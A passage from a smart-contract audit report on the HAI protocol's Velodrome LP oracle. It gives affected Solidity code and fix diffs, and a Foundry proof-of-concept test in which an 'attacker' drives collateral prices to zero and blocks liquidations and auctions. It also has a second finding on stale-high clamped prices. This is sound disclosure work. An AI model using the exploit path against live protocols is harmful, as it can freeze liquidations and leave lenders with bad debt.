    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }

... [lines 506-525 truncated]

  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
    }
  }

  function _capVolatileSingleFeedPrice(
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;

    if (token0Feed != address(0) && token1Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    } else if (token1Feed != address(0) && token0Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    }
  }

  function _validateStablePriceDeviation(uint256 _price0, uint256 _price1) internal view {
    (uint256 higherPrice, uint256 lowerPrice) = _price0 > _price1 ? (_price0, _price1) : (_price1, _price0);
    uint256 priceDeviation = FixedPointMathLib.mulDivDownFullPrecision(higherPrice, DECIMALS, lowerPrice);

    if (priceDeviation > maxStablePriceDeviation) {
      revert StablePriceDeviation();
    }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`
  - `_getAdjustedPrice()`
  - `_getFairReservesPricing()`
  - `_validateStablePriceDeviation()`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:62-69](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L62-L69)

</summary>

```solidity
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPrice(true) returns (uint256 _veloLpPrice) {
      if (_veloLpPrice == 0) return (0, false);

      _result = _calculatePriceValue(_veloLpPrice);
      _validity = _result > 0;
    } catch {
      return (0, false);
```
</details>

  - `getResultWithValidity()`

<details>
<summary>

[src/contracts/OracleRelayer.sol:121-133](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/OracleRelayer.sol#L121-L133)

</summary>

```solidity
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

    uint256 _safetyPrice =
      _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;

    uint256 _liquidationPrice = _hasValidValue
      ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
      : 0;

    safeEngine.updateCollateralPrice(_cType, _safetyPrice, _liquidationPrice);
    emit UpdateCollateralPrice(_cType, _priceFeedValue, _safetyPrice, _liquidationPrice);
```
</details>

  - `updateCollateralPrice()`

<details>
<summary>

[src/contracts/SAFEEngine.sol:169-172](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/SAFEEngine.sol#L169-L172)

</summary>

```solidity
      // either safe is less risky, or it is still safe and the owner consents
      if (_deltaDebt > 0 || _deltaCollateral < 0) {
        if (_totalDebtIssued > _safeData.lockedCollateral * __cData.safetyPrice) revert SAFEEng_SAFENotSafe();
        if (!canModifySAFE(_safe, msg.sender)) revert SAFEEng_NotSAFEAllowed();
```
</details>

  - `modifySAFECollateralization()` safety check

<details>
<summary>

[src/contracts/LiquidationEngine.sol:129-135](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/LiquidationEngine.sol#L129-L135)

</summary>

```solidity
    // --- Safety checks ---
    {
      if (
        _safeEngCData.liquidationPrice == 0
          || _safeData.lockedCollateral * _safeEngCData.liquidationPrice
            >= _safeData.generatedDebt * _safeEngCData.accumulatedRate
      ) revert LiqEng_SAFENotUnsafe();
```
</details>

  - `liquidateSAFE()`

<details>
<summary>

[src/contracts/CollateralAuctionHouse.sol:141-145](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/CollateralAuctionHouse.sol#L141-L145), [src/contracts/CollateralAuctionHouse.sol:239-265](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/CollateralAuctionHouse.sol#L239-L265)

</summary>

```solidity
  function _getCollateralPrice() internal view returns (uint256 _collateralPrice) {
    IBaseOracle _oracle = oracleRelayer().cParams(collateralType).oracle;
    bool _hasValidValue;
    (_collateralPrice, _hasValidValue) = _oracle.getResultWithValidity();
    if (!_hasValidValue) return 0;

... [lines 146-238 truncated]

    uint256 _collateralPrice = _getCollateralPrice();
    if (_collateralPrice == 0) return (0, _adjustedBid);

    (_boughtCollateral, _adjustedBid) = _getBoughtCollateral(
      _collateralPrice, _calcRedemptionPrice, _auctions[_id].amountToSell, _adjustedBid, _getAuctionDiscount(_id)
    );
  }

  /// @inheritdoc ICollateralAuctionHouse
  function buyCollateral(
    uint256 _id,
    uint256 _wad
  ) external whenEnabled returns (uint256 _boughtCollateral, uint256 _adjustedBid) {
    Auction storage _auction = _auctions[_id];
    if (_wad == 0 || _wad < _params.minimumBid) revert CAH_InvalidBid();

    // Bound max amount offered in exchange for collateral (in case someone offers more than it's necessary)
    _adjustedBid = _getAdjustedBid(_id, _wad);
    if (_adjustedBid == 0) revert CAH_InexistentAuction();

    // Read (and update) the redemption price
    uint256 _redemptionPrice = oracleRelayer().redemptionPrice();
    if (_redemptionPrice == 0) revert CAH_InvalidRedemptionPriceProvided();

    // Read and check the collateral price
    uint256 _collateralPrice = _getCollateralPrice();
    if (_collateralPrice == 0) revert CAH_CollateralOracleInvalidValue();
```
</details>

  - `_getCollateralPrice()`
  - `getCollateralBought()`
  - `buyCollateral()`

### Recommendation
Prevent stable-pool deviation breaches from making the collateral oracle unreadable. When deviation limits are exceeded, return or cache a conservative nonzero fallback LP valuation rather than reverting. Consider switching to a volatile-style fair-reserve formula or a strict lower-bound reserve-value calculation using per-token Chainlink prices during depeg conditions. This change allows `updatePrice()` to continue recording a punitive low, keeping pessimistic pricing live through the stress event.

At the protocol layer, avoid zeroing liquidation prices on temporary oracle invalidity. Preserve the last nonzero liquidation price or substitute a bounded fallback for liquidations and auctions while separately blocking new borrowing. This approach maintains liquidation and auction functionality during transient oracle failures without exposing the system to stale or manipulated pricing.

```diff
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // ... reserves and price setup ...
    
    if (stable) {
-     _validateStablePriceDeviation(price0, price1);
-     fairReservesPricing =
-       _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
+     // Check deviation but fall back to conservative pricing instead of reverting
+     (uint256 higherPrice, uint256 lowerPrice) = price0 > price1 ? (price0, price1) : (price1, price0);
+     uint256 priceDeviation = FixedPointMathLib.mulDivDownFullPrecision(higherPrice, DECIMALS, lowerPrice);
+     
+     if (priceDeviation <= maxStablePriceDeviation) {
+       fairReservesPricing =
+         _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
+     } else {
+       // Use lower-bound reserve valuation during depeg
+       uint256 totalSupply = poolContract.totalSupply();
+       uint256 value0 = FixedPointMathLib.mulDivDownFullPrecision(reserve0, price0, totalSupply);
+       uint256 value1 = FixedPointMathLib.mulDivDownFullPrecision(reserve1, price1, totalSupply);
+       fairReservesPricing = (value0 < value1 ? value0 : value1);
+     }
    } else {
      // ... volatile pricing ...
    }
  }
```

For the oracle relayer, consider preserving nonzero prices when upstream feeds become invalid:

```diff
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

-   uint256 _safetyPrice =
-     _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;
-
-   uint256 _liquidationPrice = _hasValidValue
-     ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
-     : 0;
+   if (!_hasValidValue) {
+     // Preserve last nonzero liquidation price during temporary oracle invalidity
+     // and block new borrowing via separate flag
+     return;
+   }
+
+   uint256 _safetyPrice = (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio);
+   uint256 _liquidationPrice = (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio);

    safeEngine.updateCollateralPrice(_cType, _safetyPrice, _liquidationPrice);
    emit UpdateCollateralPrice(_cType, _priceFeedValue, _safetyPrice, _liquidationPrice);
  }
```

These changes trade off some oracle precision during extreme conditions for continuous liquidation and auction availability, which better aligns with the protocol's risk management goals during market stress.

### Proof-of-Concept
<details>
<summary>`test/poc/VeloVaultRelayerZeroPricePoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

import {SAFEEngine} from '@contracts/SAFEEngine.sol';
import {OracleRelayer} from '@contracts/OracleRelayer.sol';
import {LiquidationEngine} from '@contracts/LiquidationEngine.sol';
import {CollateralAuctionHouse} from '@contracts/CollateralAuctionHouse.sol';
import {DelayedOracle} from '@contracts/oracles/DelayedOracle.sol';
import {YearnVeloVaultRelayer} from '@contracts/oracles/YearnVeloVaultRelayer.sol';
import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';

import {IBaseOracle} from '@interfaces/oracles/IBaseOracle.sol';
import {IDelayedOracle} from '@interfaces/oracles/IDelayedOracle.sol';
import {IOracleRelayer} from '@interfaces/IOracleRelayer.sol';
import {ILiquidationEngine} from '@interfaces/ILiquidationEngine.sol';
import {ICollateralAuctionHouse} from '@interfaces/ICollateralAuctionHouse.sol';
import {ISAFEEngine} from '@interfaces/ISAFEEngine.sol';
import {IYearnVault} from '@interfaces/external/IYearnVault.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';
import {RAD, RAY, WAD} from '@libraries/Math.sol';

contract MockSystemCoinOracle is IBaseOracle {
  string public symbol = 'HAI / USD';

  function getResultWithValidity() external pure returns (uint256 _result, bool _validity) {
    return (1e18, true);
  }

  function read() external pure returns (uint256 _value) {
    return 1e18;
  }
}

contract MockYearnVault is IYearnVault {
  uint256 internal _pricePerShare;
  string internal _symbol;

  constructor(uint256 pricePerShare_, string memory symbol_) {
    _pricePerShare = pricePerShare_;
    _symbol = symbol_;
  }

  function setPricePerShare(uint256 pricePerShare_) external {
    _pricePerShare = pricePerShare_;
  }

  function pricePerShare() external view returns (uint256 _value) {
    return _pricePerShare;
  }

  function symbol() external view returns (string memory _value) {
    return _symbol;
  }
}

contract DummyAccountingEngine {
  uint256 public queuedDebt;

  function pushDebtToQueue(uint256 debt) external {
    queuedDebt += debt;
  }
}

contract VeloVaultRelayerZeroPricePoC is PoCBase {
  bytes32 internal constant CTYPE = 'VELO-YV';

  struct Scenario {
    MockVeloPool pool;
    MockChainlinkFeed usdcFeed;
    MockChainlinkFeed usdceFeed;
    PessimisticVeloSingleOracle lpOracle;
    YearnVeloVaultRelayer vaultRelayer;
    DelayedOracle delayedOracle;
    SAFEEngine safeEngine;
    OracleRelayer oracleRelayer;
    LiquidationEngine liquidationEngine;
    CollateralAuctionHouse collateralAuctionHouse;
  }

  address internal alice = label('alice');
  address internal bob = label('bob');
  address internal bidder = label('bidder');
  address internal attacker = label('attacker');

  function _deployScenario() internal returns (Scenario memory s) {
    _mockSequencerUp();

    s.pool = _newMockPool(USDC, USDCE, true, 1e6, 1e6);
    s.pool.setTotalSupply(100e18);
    s.pool.setConstantObservations(300e6, 300e6, POINTS + 1);

    s.usdcFeed = _newFeed(1e8);
    s.usdceFeed = _newFeed(1e8);

    s.lpOracle = new PessimisticVeloSingleOracle(
      address(s.pool),
      address(s.usdcFeed),
      address(s.usdceFeed),
      HEARTBEAT,
      HEARTBEAT,
      POINTS,
      MAX_TWAP_OBSERVATION_INTERVAL,
      MAX_STABLE_PRICE_DEVIATION,
      MAX_PESSIMISTIC_PRICE_AGE,
      address(this)
    );
    s.lpOracle.setOperator(address(this), true);
    s.lpOracle.updatePrice();

    MockYearnVault vault = new MockYearnVault(1e18, 'yvVELO-LP');
    s.vaultRelayer = new YearnVeloVaultRelayer(vault, s.pool, IPessimisticVeloLpOracle(address(s.lpOracle)));
    s.delayedOracle = new DelayedOracle(s.vaultRelayer, 1 hours);

    s.safeEngine = new SAFEEngine(
      ISAFEEngine.SAFEEngineParams({safeDebtCeiling: type(uint256).max, globalDebtCeiling: type(uint256).max})
    );
    s.oracleRelayer = new OracleRelayer(
      address(s.safeEngine),
      IBaseOracle(address(new MockSystemCoinOracle())),
      IOracleRelayer.OracleRelayerParams({redemptionRateUpperBound: RAY * WAD, redemptionRateLowerBound: 1})
    );

    DummyAccountingEngine accountingEngine = new DummyAccountingEngine();
    s.liquidationEngine = new LiquidationEngine(
      address(s.safeEngine),
      address(accountingEngine),
      ILiquidationEngine.LiquidationEngineParams({onAuctionSystemCoinLimit: type(uint256).max, saviourGasLimit: 1e6})
    );
    s.collateralAuctionHouse = new CollateralAuctionHouse(
      address(s.safeEngine),
      address(s.liquidationEngine),
      address(s.oracleRelayer),
      CTYPE,
      ICollateralAuctionHouse.CollateralAuctionHouseParams({
        minDiscount: 0.95e18,
        maxDiscount: 0.95e18,
        perSecondDiscountUpdateRate: RAY,
        minimumBid: 1e18
      })
    );

    s.safeEngine.addAuthorization(address(s.oracleRelayer));
    s.safeEngine.addAuthorization(address(s.liquidationEngine));
    s.safeEngine.addAuthorization(address(s.collateralAuctionHouse));

    s.safeEngine.initializeCollateralType(
      CTYPE, abi.encode(ISAFEEngine.SAFEEngineCollateralParams({debtCeiling: 1_000 * RAD, debtFloor: 0}))
    );
    s.oracleRelayer.initializeCollateralType(
      CTYPE,
      abi.encode(
        IOracleRelayer.OracleRelayerCollateralParams({
          oracle: IDelayedOracle(address(s.delayedOracle)),
          safetyCRatio: RAY,
          liquidationCRatio: RAY
        })
      )
    );
    s.liquidationEngine.initializeCollateralType(
      CTYPE,
      abi.encode(
        ILiquidationEngine.LiquidationEngineCollateralParams({
          collateralAuctionHouse: address(s.collateralAuctionHouse),
          liquidationPenalty: WAD,
          liquidationQuantity: 1_000 * RAD
        })
      )
    );

    s.oracleRelayer.updateCollateralPrice(CTYPE);

    s.safeEngine.modifyCollateralBalance(CTYPE, alice, int256(10e18));
    s.safeEngine.modifyCollateralBalance(CTYPE, bob, int256(10e18));
    s.safeEngine.createUnbackedDebt(address(0), bidder, 100 * RAD);

    vm.prank(bidder);
    s.safeEngine.approveSAFEModification(address(s.collateralAuctionHouse));

    vm.startPrank(alice);
    s.safeEngine.modifySAFECollateralization(CTYPE, alice, alice, alice, int256(10e18), int256(20e18));
    vm.stopPrank();

    vm.startPrank(bob);
    s.safeEngine.modifySAFECollateralization(CTYPE, bob, bob, bob, int256(10e18), int256(20e18));
    vm.stopPrank();
  }

  function _promoteDelayedOracle(DelayedOracle delayedOracle_) internal {
    vm.prank(attacker);
    delayedOracle_.updateResult();
    vm.warp(block.timestamp + 1 hours);
    vm.prank(attacker);
    delayedOracle_.updateResult();
  }

  function test_zeroedCollateralPrice_blocksLiquidations_and_auctionSettlement() public {
    Scenario memory s = _deployScenario();

    uint256 highVaultPrice;
    bool highVaultPriceValid;
    (highVaultPrice, highVaultPriceValid) = s.delayedOracle.getResultWithValidity();
    assertTrue(highVaultPriceValid);
    assertGt(highVaultPrice, 0);

    vm.warp(block.timestamp + 1 hours);
    s.pool.setConstantObservations(50e6, 50e6, POINTS + 1);
    s.lpOracle.updatePrice();

    _promoteDelayedOracle(s.delayedOracle);
    vm.prank(attacker);
    s.oracleRelayer.updateCollateralPrice(CTYPE);

    (uint256 lowVaultPrice, bool lowVaultPriceValid) = s.delayedOracle.getResultWithValidity();
    assertTrue(lowVaultPriceValid);
    assertLt(lowVaultPrice, highVaultPrice);

    ISAFEEngine.SAFEEngineCollateralData memory pricedData = s.safeEngine.cData(CTYPE);
    ISAFEEngine.SAFE memory bobSafe = s.safeEngine.safes(CTYPE, bob);
    assertGt(pricedData.liquidationPrice, 0);
    assertLt(bobSafe.lockedCollateral * pricedData.liquidationPrice, bobSafe.generatedDebt * pricedData.accumulatedRate);

    uint256 auctionId = s.liquidationEngine.liquidateSAFE(CTYPE, alice);
    assertGt(auctionId, 0);

    s.usdceFeed.set(106_000_000, block.timestamp);
    vm.expectRevert(PessimisticVeloSingleOracle.StablePriceDeviation.selector);
    s.lpOracle.updatePrice();

    vm.warp(block.timestamp + MAX_PESSIMISTIC_PRICE_AGE + 1);
    vm.expectRevert(PessimisticVeloSingleOracle.PessimisticPriceStale.selector);
    s.lpOracle.getCurrentPoolPrice(true);

    (uint256 relayerPrice, bool relayerValid) = s.vaultRelayer.getResultWithValidity();
    assertEq(relayerPrice, 0);
    assertFalse(relayerValid);

    _promoteDelayedOracle(s.delayedOracle);

    (uint256 delayedPrice, bool delayedValid) = s.delayedOracle.getResultWithValidity();
    assertEq(delayedPrice, 0);
    assertFalse(delayedValid);

    vm.prank(attacker);
    s.oracleRelayer.updateCollateralPrice(CTYPE);

    ISAFEEngine.SAFEEngineCollateralData memory zeroedData = s.safeEngine.cData(CTYPE);
    assertEq(zeroedData.safetyPrice, 0);
    assertEq(zeroedData.liquidationPrice, 0);

    vm.expectRevert(ILiquidationEngine.LiqEng_SAFENotUnsafe.selector);
    s.liquidationEngine.liquidateSAFE(CTYPE, bob);

    vm.expectRevert(ICollateralAuctionHouse.CAH_CollateralOracleInvalidValue.selector);
    vm.prank(bidder);
    s.collateralAuctionHouse.buyCollateral(auctionId, 1e18);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/VeloVaultRelayerZeroPricePoC.t.sol -vvv`

**Impact:**

The PoC demonstrates the full claimed zero-price propagation path using the real vulnerable contracts and entrypoints.

It first creates a valid Velo-vault collateral market backed by:
- a real `PessimisticVeloSingleOracle`,
- a real `YearnVeloVaultRelayer` / `AbstractVeloVaultRelayer`,
- a real `DelayedOracle`,
- a real `OracleRelayer`,
- a real `LiquidationEngine`,
- and a real `CollateralAuctionHouse`.

The test shows:
1. the collateral type initially has a nonzero delayed vault price and can be liquidated normally;
2. a realistic LP-oracle invalidation state is reached via stable-pool depeg plus stale pessimistic pricing;
3. `AbstractVeloVaultRelayer.getResultWithValidity()` converts the upstream LP-oracle revert into `(0,false)`;
4. public `DelayedOracle.updateResult()` calls promote that invalid value into the current delayed feed;
5. public `OracleRelayer.updateCollateralPrice()` writes `safetyPrice = 0` and `liquidationPrice = 0` into `SAFEEngine`;
6. a second unsafe SAFE can no longer be liquidated because `LiquidationEngine.liquidateSAFE()` reverts with `LiqEng_SAFENotUnsafe`;
7. an already-started collateral auction can no longer be settled because `CollateralAuctionHouse.buyCollateral()` reverts with `CAH_CollateralOracleInvalidValue`.

This demonstrates concrete market-wide liquidation and auction DoS for the affected collateral type after the oracle becomes invalid.

<a id="h-06-volatile-single-feed-velo-clamp-returns-valid-stale-high-collateral-prices"></a>

## <span style="color:#f97316; font-weight:700;">H-06</span> Volatile single-feed Velo clamp returns valid stale-high collateral prices

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 659c73fb in review [4b825020](/scans/4b825020-b9ec-484f-adfd-6e74ea4a11af?finding=33635e3f-d694-4b70-b445-8665ccb398ea)

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
The pessimistic oracle path for volatile single-feed Velodrome pools stores a synthetic floor as the daily low when a sharp price drop occurs, then serves this floor as a valid collateral price for multiple days while the actual fair-reserves LP value remains lower. This enables borrowing against overvalued collateral or prevents timely liquidations after genuine market crashes, creating protocol bad debt when the stored price eventually decays.

### Description
The oracle's `_updatePrice()` logic at `PessimisticVeloSingleOracle.sol:454-478` computes the live fair-reserves LP price but records only the result of `_clampSingleFeedDailyLow()` as the day's low. For volatile single-feed pools, that function returns `max(currentPrice, clampFloor)`, where the floor anchors to the prior day's stored low and decays at most 20% per elapsed day, capped at three days.

When a real crash causes the fair-reserves price to drop more than 20% in one day, `_updatePrice()` stores the higher synthetic floor instead of the observed crash price and advances `lastValidLowDay`. On subsequent days the floor decays from this elevated anchor, so the stored lows remain stale-high.

The read path `_getAdjustedPrice()` at `PessimisticVeloSingleOracle.sol:486-535` constructs the pessimistic price by taking the minimum across stored `dailyLow` values within the two-day or three-day window. It never compares the result back to the live fair-reserves price. Consequently, after a sharp market move the pessimistic path returns a value materially above the current LP price. The same stale-high price propagates into `getCurrentVaultPriceV3()` and `getCurrentVaultPriceV2()`, both of which multiply the pessimistic LP price by the vault's assets-per-share ratio.

The provided proof-of-concept confirms that after a 95% fed-side reserve crash, `getCurrentPoolPrice(true)` returned 320,000,000 instead of the lower live price, and one day later still returned 256,000,000, while the real `YearnVeloVaultRelayer` continued serving valid vault prices of 3.2e18 and 2.56e18 that exceeded the fair vault value.

### Impact Explanation
When this oracle is deployed for collateral valuation, the stale-high pessimistic price allows borrowers to deposit crashed LP or vault tokens and borrow against the elevated oracle value, or keeps existing positions above liquidation thresholds that the real market price would breach. As the synthetic floor decays over later days, these positions become undercollateralized, leaving the protocol with bad debt. The issue spans from pool pricing into vault-token pricing through the pessimistic helpers.

### Likelihood Explanation
The path requires only a volatile single-feed pool, an operator-designated caller, and a legitimate market drop exceeding 20% in one day. The proof-of-concept demonstrates the behavior against the in-scope oracle and relayer without privileged misuse, but the repository does not include an end-to-end collateral listing or borrowing integration.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:304-364](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L304-L364)

</summary>

```solidity
  function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IERC4626 vault = IERC4626(_vault);
    address _pool = vault.asset();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    uint256 assetsPerShare = vault.previewRedeem(10 ** vault.decimals());

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * assetsPerShare) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * assetsPerShare) / DECIMALS;
    }
  }

  /*
     * @notice Gets the current price of Yearn V2 Velodrome vault token.
     * @dev Will use fair reserves and pessimistic pricing as desired, and account for vault profits.
     * @param _vault Vault token whose price we want to check..
     * @param _usePessimisticPricing Whether we use our pessimistic pricing or not.
     * @return The current price of one LP token.
     */
  function getCurrentVaultPriceV2(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IYearnVaultV2 vault = IYearnVaultV2(_vault);
    address _pool = vault.token();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    uint256 assetsPerShare = ShareValueHelper.sharesToAmount(_vault, 10 ** vault.decimals());

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * assetsPerShare) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * assetsPerShare) / DECIMALS;
    }
  }

  /*
     * @notice Gets the current price of a our Velodrome LP token.
     * @dev Will use fair reserves and pessimistic pricing if enabled.
     * @param _usePessimisticPricing Whether we use our pessimistic pricing or not.
     * @return The current price of one LP token.
     */
  function getCurrentPoolPrice(bool _usePessimisticPricing) external view returns (uint256) {
    if (_usePessimisticPricing) {
      return _getAdjustedPrice(pool);
    } else {
      return _getFairReservesPricing(pool);
    }
  }

  /**
   * @notice Returns the Chainlink feed price of the given token address.
   * @dev Will revert if price is negative or feed is not added.
   * @param _tokenIndex The index of the token to get the price of (0 or 1).
   * @return currentPrice The current price of the underlying token.
   */
  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
```
</details>

  - `getCurrentVaultPriceV3()`
  - `getCurrentVaultPriceV2()`
  - `getCurrentPoolPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:454-478](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L454-L478)

</summary>

```solidity
  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      // for volatile single-feed pools, fail soft: clamp the recorded low to this day's floor instead of
      // reverting, so a legitimate sharp drop keeps the oracle live and steps the cached low down at the
      // bounded per-day rate. no-op for stable / dual-feed pools.
      uint256 lowToStore = _clampSingleFeedDailyLow(currentPrice, day);
      dailyLow[day] = lowToStore;
      lastValidLowDay = day;
      emit RecordDailyLow(lowToStore);
    }
```
</details>

  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:486-535](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L486-L535)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // For dual-feed stable pools, refuse to serve a cached low while the trusted feeds currently show a depeg
    // beyond the allowed band: the cached low was computed under in-band conditions the oracle would now reject.
    // This makes the read path fail closed (the relayer turns the revert into invalidity) the moment a depeg
    // appears, rather than vouching for a stale in-band price until maxPessimisticPriceAge elapses.
    // Single-feed stable pools are intentionally not rechecked here: their unfed price is the lagging TWAP value,
    // so the trusted-side cap (see _capSingleFeedPrice) is the relevant defense; volatile pools have no peg band.
    if (stable && !_isSingleFeed()) {
      (uint256 price0, uint256 price1) = getTokenPrices();
      _validateStablePriceDeviation(price0, price1);
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:707-753](https://github.com/hai-on-op/core/blob/659c73fbf66e046c2a82ec6fd212e87f3b1129a6/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L707-L753)

</summary>

```solidity
  /// @notice Fail-soft daily-low floor for volatile single-feed pools.
  /// @dev Returns the value that should actually be stored as the day's low: the live price, or the day's floor
  ///  if the live price is below it. The floor is frozen on the first recorded low of each day and anchored to
  ///  the carry-in low from a prior day (never the evolving intra-day low), so the bound is a fixed per-day
  ///  reference rather than a value that ratchets down with each same-day update (L-12). After a keeper gap the
  ///  floor decays 20% per elapsed day, capped, so a missed day still enforces a bound instead of no-oping
  ///  (L-16). Because we clamp rather than revert, a legitimate sharp drop is recorded at the floor and the
  ///  oracle stays live, stepping the cached low down on subsequent days instead of freezing (L-20/L-22).
